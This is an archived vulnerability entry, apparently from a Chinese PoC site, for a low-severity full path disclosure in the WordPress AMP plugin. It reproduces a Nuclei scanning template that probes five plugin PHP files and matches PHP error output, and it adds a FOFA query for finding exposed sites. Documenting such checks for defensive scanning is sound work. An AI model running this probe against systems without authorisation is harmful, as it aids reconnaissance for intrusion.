---
title: 'wordpress-amp-fpd: WordPress AMP - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress AMP
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-amp-fpd.yaml
biupoc_url: https://poc.biu.life/ti/tFwq5q9BBqifa0Cwz5L25s0UrEXZ3OSXeOXkinND8pfi_VrllQ3BGxWD4PqVuzujNL74A9oGQhK60rXHWQ7IyoerRI-9himOelsf
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-amp-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-amp-full-path-disclosure_28408
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20381380105
- https://cve.imfht.com/poc_detail/b1c789efe3f492d301f1fcc4aa110df7ed75799f
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20381379334
---

# wordpress-amp-fpd: WordPress AMP - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tFwq5q9BBqifa0Cwz5L25s0UrEXZ3OSXeOXkinND8pfi_VrllQ3BGxWD4PqVuzujNL74A9oGQhK60rXHWQ7IyoerRI-9himOelsf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress AMP
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WordPress AMP - Accelerated Mobile Pages plugin was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated access to the full application path.

## PoC

```yaml
id: wordpress-amp-fpd

info:
  name: WordPress AMP - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The WordPress AMP - Accelerated Mobile Pages plugin was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated access to the full application path.
  reference:
    - https://wordpress.org/plugins/accelerated-mobile-pages/
  metadata:
    max-request: 5
    vendor: wordpress
    product: accelerated-mobile-pages
    fofa-query: body="/wp-content/plugins/accelerated-mobile-pages"
  tags: wordpress,wp,wp-plugin,accelerated-mobile-pages,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/accelerated-mobile-pages/includes/options/redux-core/framework.php"
      - "{{BaseURL}}/wp-content/plugins/accelerated-mobile-pages/includes/options/admin-config.php"
      - "{{BaseURL}}/wp-content/plugins/accelerated-mobile-pages/includes/thirdparty-compatibility.php"
      - "{{BaseURL}}/wp-content/plugins/accelerated-mobile-pages/templates/starter-flavor.php"
      - "{{BaseURL}}/wp-content/plugins/accelerated-mobile-pages/classes/class-flavor.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'contains(body, "accelerated-mobile-pages")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 4b0a00483046022100ff24fecd63959235c56a8f9a8afb94efe0fc7542fa5edcf23b124c38da35562c022100bf93018e96244b9d4dae2b2f9aa8a53bf2fa8d19a38dc75a9b9b4a1a3455566f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-amp-fpd-wordpress-amp-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-amp-fpd-wordpress-amp-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-amp-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-amp-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-amp-full-path-disclosure_28408
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20381380105
- https://cve.imfht.com/poc_detail/b1c789efe3f492d301f1fcc4aa110df7ed75799f
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20381379334
